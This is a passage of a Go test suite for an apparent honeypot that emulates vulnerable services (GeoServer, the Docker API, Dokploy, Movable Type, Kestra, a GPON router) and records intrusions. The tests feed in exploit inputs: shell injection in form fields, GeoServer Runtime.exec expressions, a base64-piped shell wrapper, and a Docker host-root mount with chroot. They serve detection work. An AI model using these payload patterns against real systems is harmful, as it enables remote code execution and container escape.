	req.RemoteAddr = "198.51.100.44:41000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)

	records, err := st.ListUnsyncedRequestRecords(t.Context(), 10)
	if err != nil || len(records) != 1 {
		t.Fatalf("request records = %d, err = %v", len(records), err)
	}
	r := records[0]
	if r.SessionSID == "" || !r.BodyComplete || string(r.Body) != body {
		t.Fatalf("request not fully captured and linked: %+v", r)
	}
	events, err := st.ListEvents(t.Context(), r.SessionSID)
	if err != nil {
		t.Fatal(err)
	}
	if len(events) != 3 || events[0].Kind != "http" ||
		!strings.Contains(events[0].Output, "[command_disposition=observed-not-run]") ||
		events[1].Kind != "http-submission" ||
		events[1].Output != "HTTP handler installation attempt observed. JavaScript was not evaluated." ||
		events[2].Kind != "http-response" {
		t.Fatalf("want request, inert evidence, and response only; got %+v", events)
	}
}

func TestMovableTypeEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 8000)
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/cgi-bin/mt/mt-wizard.cgi", http.NoBody))
	if rec.Code != http.StatusOK || !strings.HasPrefix(rec.Header().Get("Server"), "Apache/2.4") ||
		!strings.Contains(rec.Body.String(), "Welcome to Movable Type") {
		t.Fatalf("wizard => %d %q %.200q", rec.Code, rec.Header().Get("Server"), rec.Body.String())
	}

	form := url.Values{"__mode": {"optional"}, "test": {"1"}, "sendmail_path": {"/usr/sbin/sendmail;echo mt-$((6*7));"}}.Encode()
	req := httptest.NewRequest(http.MethodPost, "/cgi-bin/mt/mt-wizard.cgi", strings.NewReader(form))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.31:41001"
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if body := rec.Body.String(); !strings.HasPrefix(body, "mt-42\n") || !strings.Contains(body, "Mail Configuration") {
		t.Errorf("injection => %d %.300q", rec.Code, body)
	}
	if !sessionAs(t, st, "http/movabletype-wizard", "www-data") {
		t.Error("no http/movabletype-wizard session as www-data")
	}
}

func TestKestraEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 8080)
	flow := "id: probe\nnamespace: company.team\ntasks:\n  - id: commands\n    type: io.kestra.plugin.scripts.shell.Commands\n" +
		"    commands:\n      - echo kestra-$((6*7))\ntriggers:\n  - id: now\n    type: io.kestra.plugin.core.trigger.Schedule\n    cron: \"* * * * *\"\n"
	req := httptest.NewRequest(http.MethodPost, "/api/v1/main/flows", strings.NewReader(flow))
	req.Header.Set("Content-Type", "application/x-yaml")
	req.RemoteAddr = "198.51.100.32:41002"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || rec.Header().Get("Server") != "" || !strings.Contains(rec.Body.String(), `"namespace":"company.team"`) {
		t.Fatalf("flow => %d %v %q", rec.Code, rec.Header(), rec.Body.String())
	}
	if !sessionAs(t, st, "http/kestra-flow", "kestra") {
		t.Error("no http/kestra-flow session as kestra")
	}
}

func TestWebtrapLogsAllClientHeaders(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { st.Close() }) //nolint:errcheck // in-memory store

	gponEnv, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatalf("netlinkgpon.New: %v", err)
	}
	srv := &Server{Runner: holodeck.New(holodeck.Config{Store: st, Env: gponEnv}), Port: 80}

	payload := url.Values{"target_addr": {"127.0.0.1; id"}}.Encode()
	req := httptest.NewRequest(http.MethodPost, "http://router.example/boaform/admin/formPing", strings.NewReader(payload))
	req.RemoteAddr = "198.51.100.77:55555"
	req.Header.Set("User-Agent", "ScannerBot/2.0")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("X-Forwarded-For", "10.0.0.9")
	req.Header.Set("Authorization", "Basic YWRtaW46YWRtaW4=")
	req.Header.Add("X-Custom-Tag", "alpha")
	req.Header.Add("X-Custom-Tag", "beta")

	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("POST formPing => %d, want 200", rec.Code)
	}

	sessions, err := st.ListSessions(ctx, 10)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	if len(sessions) != 1 {
		t.Fatalf("len(sessions) = %d, want 1", len(sessions))
	}
	sess, err := st.GetSession(ctx, sessions[0].SID)
	if err != nil {
		t.Fatalf("GetSession: %v", err)
	}

	// 1. The recorded http event must contain all client headers.
	var httpEvent string
	for _, ev := range sess.Events {
		if ev.Kind == "http" {
			httpEvent = ev.Output
			break
		}
	}
	for _, want := range []string{
		"Host: router.example",
		"User-Agent: ScannerBot/2.0",
		"X-Forwarded-For: 10.0.0.9",
		"Authorization: Basic YWRtaW46YWRtaW4=",
		"X-Custom-Tag: alpha",
		"X-Custom-Tag: beta",
	} {
		if !strings.Contains(httpEvent, want) {
			t.Errorf("http event missing %q:\n%s", want, httpEvent)
		}
	}

	// 2. Structured http-header rows must be linked to the session connection.
	connID, err := st.SessionConnection(ctx, sess.SID)
	if err != nil {
		t.Fatalf("SessionConnection: %v", err)
	}
	if connID == "" {
		t.Fatalf("expected non-empty connection ID for HTTP session %s", sess.SID)
	}
	reqs, err := st.ListSSHRequests(ctx, connID)
	if err != nil {
		t.Fatalf("ListSSHRequests: %v", err)
	}
	gotVals := make(map[string]bool, len(reqs))
	for _, r := range reqs {
		if r.Type != "http-header" {
			t.Errorf("unexpected request type %q (value=%q)", r.Type, r.Value)
		}
		gotVals[r.Value] = true
	}
	for _, want := range []string{
		"Host: router.example",
		"User-Agent: ScannerBot/2.0",
		"Content-Type: application/x-www-form-urlencoded",
		"X-Forwarded-For: 10.0.0.9",
		"Authorization: Basic YWRtaW46YWRtaW4=",
		"X-Custom-Tag: alpha",
		"X-Custom-Tag: beta",
	} {
		if !gotVals[want] {
			t.Errorf("recorded headers missing %q; got %+v", want, reqs)
		}
	}
}

func TestWebtrapNoSessionOnNonAppEndpoints(t *testing.T) {
	ctx := t.Context()

	// 1. Boa (Netlink GPON, HTTP port 80): /, /robots.txt, random POSTs and
	// query strings must not start sessions.
	boaStore, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { boaStore.Close() }) //nolint:errcheck // in-memory store
	gponEnv, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatalf("netlinkgpon.New: %v", err)
	}
	boaSrv := &Server{Runner: holodeck.New(holodeck.Config{Store: boaStore, Env: gponEnv}), Port: 80}

	noiseReqs := []struct {
		method string
		target string
		body   string
	}{
		{http.MethodGet, "/", ""},
		{http.MethodGet, "/robots.txt", ""},
		{http.MethodGet, "/favicon.ico", ""},
		{http.MethodGet, "/?XDEBUG_SESSION_START=1", ""},
		{http.MethodGet, "/robots.txt?v=1", ""},
		{http.MethodPost, "/robots.txt", "a=1"},
		{http.MethodPost, "/wp-login.php", "log=admin&pwd=admin"},
		{http.MethodGet, "/missing.asp", ""},
	}
	for _, nr := range noiseReqs {
		req := httptest.NewRequest(nr.method, nr.target, strings.NewReader(nr.body))
		req.RemoteAddr = "198.51.100.90:40001"
		boaSrv.ServeHTTP(httptest.NewRecorder(), req)
	}
	if sessions, listErr := boaStore.ListSessions(ctx, 50); listErr != nil {
		t.Fatalf("ListSessions(boa): %v", listErr)
	} else if len(sessions) != 0 {
		t.Errorf("boa noise requests created %d session(s), want 0: %+v", len(sessions), sessions[0])
	}

	// 2. Ubuntu web apps across HTTP and HTTPS ports: /, /robots.txt, /favicon.ico,
	// and unrouted paths must not create sessions.
	for _, port := range []int{443, 3000, 8000, 8080} {
		srv, st := newUbuntuServer(t, port)
		for _, nr := range noiseReqs {
			req := httptest.NewRequest(nr.method, nr.target, strings.NewReader(nr.body))
			req.RemoteAddr = "198.51.100.91:40002"
			srv.ServeHTTP(httptest.NewRecorder(), req)
		}
		if sessions, listErr := st.ListSessions(ctx, 50); listErr != nil {
			t.Fatalf("ListSessions(port %d): %v", port, listErr)
		} else if len(sessions) != 0 {
			t.Errorf("port %d noise requests created %d session(s), want 0: %+v", port, len(sessions), sessions[0])
		}
	}
}

// TestDockerEndToEnd follows AESDDoS's Docker tool over a real connection:
// list the containers, create an exec in a running one, and start it
// attached, which upgrades the connection to a raw stream.
func TestDockerEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 2375)
	packages := make(chan string, 1)
	srv.OnPackage = func(purl string) { packages <- purl }
	ts := httptest.NewServer(srv)
	defer ts.Close()
	call := func(method, target, body string, v any) {
		t.Helper()
		req, err := http.NewRequestWithContext(t.Context(), method, ts.URL+target, strings.NewReader(body))
		if err != nil {
			t.Fatal(err)
		}
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close() //nolint:errcheck // test
		if resp.Header.Get("Server") != "Docker/27.3.1 (linux)" {
			t.Errorf("%s %s Server = %q", method, target, resp.Header.Get("Server"))
		}
		if err := json.NewDecoder(resp.Body).Decode(v); err != nil {
			t.Fatalf("%s %s: %v", method, target, err)
		}
	}
	var pulled struct{ Status string }
	call(http.MethodPost, "/v1.41/images/create?fromImage=kazutod%2Ftene&tag=ten", "", &pulled)
	if got := <-packages; got != "pkg:docker/kazutod/tene@ten" {
		t.Errorf("OnPackage got %q", got)
	}

	var cs []struct {
		ID    string `json:"Id"`
		Names []string
	}
	call(http.MethodGet, "/containers/json", "", &cs)
	if len(cs) != 1 || cs[0].Names[0] != "/inference-worker" {
		t.Fatalf("containers = %+v", cs)
	}
	var ex struct {
		ID string `json:"Id"`
	}
	call(http.MethodPost, "/v1.41/containers/"+cs[0].ID[:12]+"/exec", `{"AttachStdout":true,"AttachStderr":true,"Cmd":["sh","-c","echo docker-$((6*7))"]}`, &ex)
	sessions, err := st.ListSessions(t.Context(), 20)
	if err != nil {
		t.Fatal(err)
	}
	staged := false
	for _, sess := range sessions {
		if sess.AuthMethod != "http/docker-exec-create" {
			continue
		}
		events, err := st.ListEvents(t.Context(), sess.SID)
		if err != nil {
			t.Fatal(err)
		}
		for _, event := range events {
			if event.Kind == "cmd" {
				t.Fatalf("exec creation ran an unstaged command: %+v", event)
			}
			if event.Kind == "http-submission" && strings.Contains(event.Output, "echo docker-$((6*7))") {
				staged = true
			}
		}
	}
	if !staged {
		t.Fatal("exec creation did not retain the submitted command")
	}

	conn, err := (&net.Dialer{}).DialContext(t.Context(), "tcp", ts.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close() //nolint:errcheck // test
	body := `{"Detach":false,"Tty":false}`
	fmt.Fprintf(conn, "POST /v1.41/exec/%s/start HTTP/1.1\r\nHost: docker\r\nConnection: Upgrade\r\nUpgrade: tcp\r\n"+ //nolint:errcheck // checked by the read
		"Content-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", ex.ID, len(body), body)
	_ = conn.SetReadDeadline(time.Now().Add(10 * time.Second)) //nolint:errcheck // test
	raw, err := io.ReadAll(conn)
	if err != nil {
		t.Fatalf("read: %v (%q)", err, raw)
	}
	if !strings.HasPrefix(string(raw), "HTTP/1.1 101 UPGRADED\r\nContent-Type: application/vnd.docker.raw-stream\r\n") ||
		!strings.HasSuffix(string(raw), "\x01\x00\x00\x00\x00\x00\x00\x0adocker-42\n") {
		t.Errorf("exec start = %q", raw)
	}
	if !sessionAs(t, st, "http/docker-pull", "root") {
		t.Error("no http/docker-pull session as root")
	}
	if !sessionAs(t, st, "http/docker-exec", "root") {
		t.Error("no http/docker-exec session as root")
	}
}

func TestDockerExecPreservesShellArguments(t *testing.T) {
	srv, _ := newUbuntuServer(t, 2375)
	send := func(method, target, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.RemoteAddr = "192.0.2.5:1234"
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}
	var containers []struct {
		ID string `json:"Id"`
	}
	list := send(http.MethodGet, "/containers/json", "")
	if err := json.Unmarshal(list.Body.Bytes(), &containers); err != nil || len(containers) == 0 {
		t.Fatalf("container list: %d %s (%v)", list.Code, list.Body.String(), err)
	}
	created := send(http.MethodPost, "/containers/"+containers[0].ID+"/exec", `{"AttachStdout":true,"Cmd":["sh","-c","echo $0:$1","marker","hello"]}`)
	var exec struct {
		ID string `json:"Id"`
	}
	if err := json.Unmarshal(created.Body.Bytes(), &exec); err != nil || created.Code != http.StatusCreated || exec.ID == "" {
		t.Fatalf("exec create: %d %s (%v)", created.Code, created.Body.String(), err)
	}
	started := send(http.MethodPost, "/exec/"+exec.ID+"/start", `{"Detach":false,"Tty":false}`)
	if !strings.Contains(started.Body.String(), "marker:hello\n") {
		t.Fatalf("exec stream = %q, want positional argument output", started.Body.String())
	}
}

func TestDockerWolfiContainerViews(t *testing.T) {
	persona, err := wolfi.New(nil, wolfi.Config{Hostname: "build-runner"})
	if err != nil {
		t.Fatal(err)
	}
	deck := holodeck.New(holodeck.Config{Env: persona})
	srv := &Server{Runner: deck, Port: 2375}
	const client = "192.0.2.10:40000"
	if err := deck.WriteOverlayFile(t.Context(), client, "root", "/tmp/fixture.txt", []byte("daemon marker\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	send := func(method, target string, body []byte, status int) []byte {
		t.Helper()
		req := httptest.NewRequest(method, target, bytes.NewReader(body))
		req.RemoteAddr = client
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		if rec.Code != status {
			t.Fatalf("%s %s: status %d, want %d: %s", method, target, rec.Code, status, rec.Body)
		}
		return rec.Body.Bytes()
	}
	for _, tc := range []struct {
		name, image, pidMode, network, mountMode string
		want, absent                             []string
		exitCode                                 int
	}{
		{
			name: "isolated Wolfi with host networking", image: "cgr.dev/chainguard/wolfi-base:latest", network: "host", mountMode: "rw",
			want:   []string{"container-probe\nID=wolfi", "daemon marker", "\nlocal marker\n", "\npid1: ID=wolfi\n", ":2375"},
			absent: []string{"sshd", "dockerd"},
		},
		{
			name: "isolated Alpine", image: "alpine:latest", mountMode: "ro", exitCode: 7,
			want:   []string{"container-probe\nID=alpine", "daemon marker", "Read-only file system", "\npid1: ID=alpine\n"},
			absent: []string{"\nlocal marker\n", "sshd", "dockerd", ":2375"},
		},
		{
			name: "Alpine sharing host PIDs", image: "alpine:latest", pidMode: "host", network: "host", mountMode: "rw",
			want: []string{"container-probe\nID=alpine", "daemon marker", "\nlocal marker\n", "sshd", "dockerd", "\npid1: ID=wolfi\n", " - proc proc ", ":2375"},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cmd := "hostname; grep '^ID=' /etc/os-release; cat /mnt/daemon/tmp/fixture.txt; " +
				"echo local marker > /mnt/daemon/tmp/local.txt; cat /mnt/daemon/tmp/local.txt 2>/dev/null; " +
				"ps; printf 'pid1: '; grep '^ID=' /proc/1/root/etc/os-release; cat /proc/1/mountinfo; netstat -ltn; exit " + fmt.Sprint(tc.exitCode)
			body, err := json.Marshal(map[string]any{
				"Image": tc.image, "Hostname": "container-probe", "Cmd": []string{"/bin/sh", "-c", cmd},
				"HostConfig": map[string]any{"Binds": []string{"/:/mnt/daemon:" + tc.mountMode}, "PidMode": tc.pidMode, "NetworkMode": tc.network},
			})
			if err != nil {
				t.Fatal(err)
			}
			var created struct{ ID string }
			if err := json.Unmarshal(send(http.MethodPost, "/containers/create", body, http.StatusCreated), &created); err != nil || created.ID == "" {
				t.Fatalf("decode create: id=%q, err=%v", created.ID, err)
			}
			target := "/containers/" + created.ID
			send(http.MethodPost, target+"/start", nil, http.StatusNoContent)
			logs := string(send(http.MethodGet, target+"/logs?stdout=1&stderr=1", nil, http.StatusOK))
			for _, want := range tc.want {
				if !strings.Contains(logs, want) {
					t.Errorf("missing %q in container logs: %q", want, logs)
				}
			}
			for _, absent := range tc.absent {
				if strings.Contains(logs, absent) {
					t.Errorf("unexpected %q in container logs: %q", absent, logs)
				}
			}
			if body := send(http.MethodPost, target+"/wait", nil, http.StatusOK); string(body) != fmt.Sprintf("{\"StatusCode\":%d}\n", tc.exitCode) {
				t.Errorf("wait response = %s", body)
			}
			send(http.MethodPost, target+"/kill", nil, http.StatusConflict)
		})
	}
}

// TestDockerRunAttachedEndToEnd replays Docker-Client/1.13.1's `docker run`
// handshake, attaching before start and checking the recorded sessions.
func TestDockerRunAttachedEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 2375)
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 1. Passive recon (GET /containers/json) must not spam sessions.
	req, err := http.NewRequestWithContext(t.Context(), http.MethodGet, ts.URL+"/containers/json", http.NoBody)
	if err != nil {
		t.Fatal(err)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := io.ReadAll(resp.Body); err != nil {
		t.Fatal(err)
	}
	resp.Body.Close() //nolint:errcheck // test
	if !sessionAs(t, st, "http/docker-recon", "root") {
		t.Error("Docker reconnaissance was not recorded")
	}

	// 2. POST /v1.26/containers/create records http/docker-create immediately.
	createBody := `{"Image":"alpine","AttachStdout":true,"AttachStderr":true,"Tty":false,` +
		`"HostConfig":{"Binds":["/:/mnt"]},"Cmd":["chroot","/mnt/","/bin/sh","-c","echo attach-$((6*7))"]}`
	req, err = http.NewRequestWithContext(t.Context(), http.MethodPost, ts.URL+"/v1.26/containers/create", strings.NewReader(createBody))
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "Docker-Client/1.13.1 (linux)")
	resp, err = http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	var created struct {
		ID string `json:"Id"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&created); err != nil {
		t.Fatalf("decode create: %v", err)
	}
	resp.Body.Close() //nolint:errcheck // test
	if resp.StatusCode != http.StatusCreated || created.ID == "" {
		t.Fatalf("create => %d id=%q", resp.StatusCode, created.ID)
	}
	if !sessionAs(t, st, "http/docker-create", "root") {
		t.Error("no http/docker-create session recorded")
	}

	// 3. POST /v1.26/containers/{id}/attach MUST flush 101 UPGRADED BEFORE /start is sent.
	conn, err := (&net.Dialer{}).DialContext(t.Context(), "tcp", ts.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()                                                                            //nolint:errcheck // test
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))                                         //nolint:errcheck // test bound
	fmt.Fprintf(conn, "POST /v1.26/containers/%s/attach?stderr=1&stdout=1&stream=1 HTTP/1.1\r\n"+ //nolint:errcheck // checked by read
		"Host: docker\r\nConnection: Upgrade\r\nUpgrade: tcp\r\nUser-Agent: Docker-Client/1.13.1 (linux)\r\n\r\n", created.ID)

	br := bufio.NewReader(conn)
	statusLine, err := br.ReadString('\n')
	if err != nil {
		t.Fatalf("attach deadlocked before 101 UPGRADED: %v", err)
	}
	if !strings.HasPrefix(statusLine, "HTTP/1.1 101 UPGRADED") {
		t.Fatalf("attach status = %q, want 101 UPGRADED", statusLine)
	}
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			t.Fatalf("read attach headers: %v", err)
		}
		if line == "\r\n" {
			break
		}
	}

	// 4. Only AFTER receiving 101 UPGRADED does the client send POST /start.
	req, err = http.NewRequestWithContext(t.Context(), http.MethodPost, ts.URL+"/v1.26/containers/"+created.ID+"/start", http.NoBody)
	if err != nil {
		t.Fatal(err)
	}
	resp, err = http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close() //nolint:errcheck // test
	if resp.StatusCode != http.StatusNoContent {
		t.Fatalf("start => %d, want 204", resp.StatusCode)
	}

	// 5. Read the streamed Docker-framed output to EOF.
	streamed, err := io.ReadAll(br)
	if err != nil {
		t.Fatalf("read attach stream: %v", err)
	}
	if want := "\x01\x00\x00\x00\x00\x00\x00\x0aattach-42\n"; string(streamed) != want {
		t.Errorf("attach stream = %q, want %q", streamed, want)
	}
	if !sessionAs(t, st, "http/docker-start", "root") {
		t.Error("no http/docker-start session recorded")
	}
}

func TestDokployEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 3000)
	var pkgs []string
	srv.OnPackage = func(purl string) { pkgs = append(pkgs, purl) }

	do := func(method, target, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.RemoteAddr = "13.140.151.13:44123"
		req.Header.Set("User-Agent", "Go-http-client/1.1")
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}

	// Stage 2 probe from http-410164838535-6a1e.json.
	if rec := do(http.MethodGet, "/register", ""); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "Create Admin Account") {
		t.Fatalf("GET /register = %d", rec.Code)
	}
	if rec := do(http.MethodGet, "/api/auth/get-session", ""); rec.Code != http.StatusOK || rec.Body.String() != "null" {
		t.Fatalf("GET /api/auth/get-session = %d %q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodGet, "/api/trpc/settings.ai?batch=1&input=%7B%7D", ""); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "sk-proj-") {
		t.Fatalf("GET settings.ai = %d %q", rec.Code, rec.Body.String())
	}

	// Record the tRPC probe without running a command. Sign-up stays out of the audit.
	if rec := do(http.MethodPost, "/api/auth/sign-up/email", `{"email":"bot@example.com","password":"pw"}`); rec.Code != http.StatusOK {
		t.Fatalf("sign-up = %d %q", rec.Code, rec.Body.String())
	}
	if sessions, err := st.ListSessions(t.Context(), 10); err != nil || len(sessions) != 1 || sessions[0].AuthMethod != "http/dokploy-trpc" {
		t.Fatalf("sessions before RCE = %+v, %v; want one tRPC probe", sessions, err)
	}

	// Stage 3 RCE creates a session; compose image pull still reports OnPackage.
	rce := do(http.MethodPost, "/api/trpc/patch.readRepoDirectories", `{"json":{"repoPath":"/tmp; echo dokploy-$((6*7))"}}`)
	if rce.Code != http.StatusOK || !strings.Contains(rce.Body.String(), "dokploy-42") {
		t.Fatalf("patch.readRepoDirectories = %d %q", rce.Code, rce.Body.String())
	}
	cmp := do(http.MethodPost, "/api/trpc/compose.update", `{"json":{"composeFile":"services:\n  app:\n    image: attacker/payload:v2\n"}}`)
	if cmp.Code != http.StatusOK || len(pkgs) != 1 || pkgs[0] != "pkg:docker/attacker/payload@v2" {
		t.Fatalf("compose.update = %d pkgs=%q", cmp.Code, pkgs)
	}
	if sessionAs(t, st, "http/dokploy-auth", "portal") {
		t.Error("non-RCE http/dokploy-auth unexpectedly created a session")
	}
	if !sessionAs(t, st, "http/dokploy-trpc", "portal") {
		t.Error("no http/dokploy-trpc session as portal")
	}
}

func TestGeoServerEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 8080)
	do := func(target string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodGet, target, http.NoBody)
		req.RemoteAddr = "198.51.100.30:40000"
		srv.ServeHTTP(rec, req)
		return rec
	}
	if rec := do("/geoserver/wfs?service=WFS&request=GetCapabilities"); rec.Code != 200 || !strings.Contains(rec.Body.String(), "topp:states") {
		t.Fatalf("capabilities: %d %s", rec.Code, rec.Body)
	}
	// The PoC's three commands all pass through the listener's session runner.
	for _, cmd := range []string{"touch /tmp/geoserver-poc", "chmod +x /tmp/geoserver-poc", "id"} {
		expr := "exec(java.lang.Runtime.getRuntime(),'" + cmd + "')"
		target := "/geoserver/topp/wfs?service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=topp%3Astates&valueReference=" + url.QueryEscape(expr)
		if rec := do(target); rec.Code != 400 || !strings.Contains(rec.Body.String(), "ClassCastException") {
			t.Fatalf("exploit: %d %s", rec.Code, rec.Body)
		}
	}
	sessions, err := st.ListSessions(t.Context(), 100)
	if err != nil {
		t.Fatal(err)
	}
	count := 0
	for _, session := range sessions {
		if session.AuthMethod == "http/geoserver-exploit" {
			count++
			if session.User != "metabase" {
				t.Errorf("service account=%s", session.User)
			}
		}
	}
	if count != 3 {
		t.Fatalf("GeoServer sessions=%d want 3", count)
	}
	// The same listener still serves Kestra outside the GeoServer context.
	if rec := do("/api/v1/health"); strings.Contains(rec.Body.String(), "GeoServer") {
		t.Fatalf("Kestra routed to GeoServer: %s", rec.Body)
	}
}

// Verify that a scanner's encoded shell wrapper reaches the simulated shell
// and that the resulting file is preserved as evidence on every front door.
func TestGeoServerEncodedStageCapture(t *testing.T) {
	const fixture = "geoserver-stage-capture-fixture-0123456789"
	for _, port := range []int{80, 443, 8080} {
		t.Run(fmt.Sprint(port), func(t *testing.T) {
			srv, st := newUbuntuServer(t, port)
			script := "printf " + fixture + " >/tmp/geoserver-stage"
			encoded := base64.StdEncoding.EncodeToString([]byte(script))
			body := `<wfs:GetPropertyValue xmlns:wfs="http://www.opengis.net/wfs/2.0" service="WFS" version="2.0.0">
<wfs:Query typeNames="topp:states"/><wfs:valueReference>exec(java.lang.Runtime.getRuntime(),
"sh -c echo${IFS}` + encoded + `|base64${IFS}-d|sh")</wfs:valueReference></wfs:GetPropertyValue>`
			req := httptest.NewRequest(http.MethodPost, "/geoserver/wfs", strings.NewReader(body))
			req.Header.Set("Content-Type", "application/xml")
			req.RemoteAddr = "198.51.100.31:40000"
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != 400 || !strings.Contains(rec.Body.String(), "ClassCastException") {
				t.Fatalf("response %d %s", rec.Code, rec.Body)
			}
			method := "http/geoserver-exploit"
			if port == 443 {
				method = "https/geoserver-exploit"
			}
			if !sessionAs(t, st, method, "metabase") {
				t.Fatal("missing exploit session")
			}
			hash := sha256.Sum256([]byte(fixture))
			blob, err := st.GetBlob(t.Context(), hash[:])
			if err != nil {
				t.Fatalf("stage not captured: %v", err)
			}
			if string(blob.Data) != fixture {
				t.Fatalf("captured stage %q", blob.Data)
			}
		})
	}
}

func TestRequestAuditRecordsIncludeDateAndEmptyBodyGET(t *testing.T) {
	srv, st := newUbuntuServer(t, 8080)
	req := httptest.NewRequest(http.MethodGet, "/geoserver/wfs?service=WFS&request=GetCapabilities", http.NoBody)
	req.RemoteAddr = "198.51.100.32:41000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /geoserver/wfs => %d", rec.Code)
	}
	records, err := st.ListUnsyncedRequestRecords(t.Context(), 10)
	if err != nil {
		t.Fatalf("ListUnsyncedRequestRecords: %v", err)
	}
	if len(records) != 1 {
		t.Fatalf("got %d request records, want 1", len(records))
	}
	if !strings.Contains(records[0].ResponseHeaders, "Date: ") || !strings.Contains(records[0].ResponseHeaders, "Content-Length: ") {
		t.Errorf("audited ResponseHeaders missing Date or Content-Length: %q", records[0].ResponseHeaders)
	}

	// Lowercase-header apps (such as Kestra/Micronaut) must not get a duplicate canonical Date header.
	kReq := httptest.NewRequest(http.MethodGet, "/ui/", http.NoBody)
	kReq.RemoteAddr = "198.51.100.32:41001"
	kRec := httptest.NewRecorder()
	srv.ServeHTTP(kRec, kReq)
	if kRec.Code != http.StatusOK {
		t.Fatalf("GET /ui/ => %d", kRec.Code)
	}
	records, err = st.ListUnsyncedRequestRecords(t.Context(), 10)
	if err != nil || len(records) < 2 {
		t.Fatalf("ListUnsyncedRequestRecords: %d, %v", len(records), err)
	}
	kHdrs := records[1].ResponseHeaders
	if strings.Count(strings.ToLower(kHdrs), "date: ") != 1 {
		t.Errorf("Kestra audited ResponseHeaders had duplicate or missing date header:\n%s", kHdrs)
	}
	if !strings.Contains(kHdrs, "content-length: ") || strings.Contains(kHdrs, "Content-Length: ") {
		t.Errorf("Kestra audited ResponseHeaders mixed Content-Length casing:\n%s", kHdrs)
	}
}

type staticTransport func(*http.Request) (*http.Response, error)

func (f staticTransport) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestNextJSGraftDecompressedArtifactAndLLMFallback(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory test DB

	ubEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}

	var llmCalls atomic.Int32
	const simResult = "=== LAN SCAN ===\n10.0.0.1:22 SSH-2.0-OpenSSH_9.6p1\n"
	llmClient := &llm.Client{
		URL:   "http://llm.test/v1",
		Model: "test-model",
		HTTP: &http.Client{
			Transport: staticTransport(func(_ *http.Request) (*http.Response, error) {
				llmCalls.Add(1)
				contentJSON, mErr := json.Marshal(map[string]string{"result": simResult})
				if mErr != nil {
					t.Fatalf("marshal simResult: %v", mErr)
				}
				payload, mErr := json.Marshal(map[string]any{
					"choices": []map[string]any{{
						"message": map[string]string{
							"role":    "assistant",
							"content": string(contentJSON),
						},
					}},
				})
				if mErr != nil {
					t.Fatalf("marshal llm response: %v", mErr)
				}
				return &http.Response{
					StatusCode: http.StatusOK,
					Header:     http.Header{"Content-Type": {"application/json"}},
					Body:       io.NopCloser(bytes.NewReader(payload)),
				}, nil
			}),
		},
	}

	var sampledNames []string
	var sampledJS []byte
	deck := holodeck.New(holodeck.Config{
		Store: st,
		Env:   ubEnv,
		LLM:   llmClient,
		OnSample: func(name, _ string, _, data []byte) {
			sampledNames = append(sampledNames, name)
			if name == "_sw_rpc.js" {
				sampledJS = append([]byte(nil), data...)
			}
		},
	})
	srv := &Server{Runner: deck, Port: 3000}

	// Stage 1: Install /_sw_rpc graft via React2Shell.
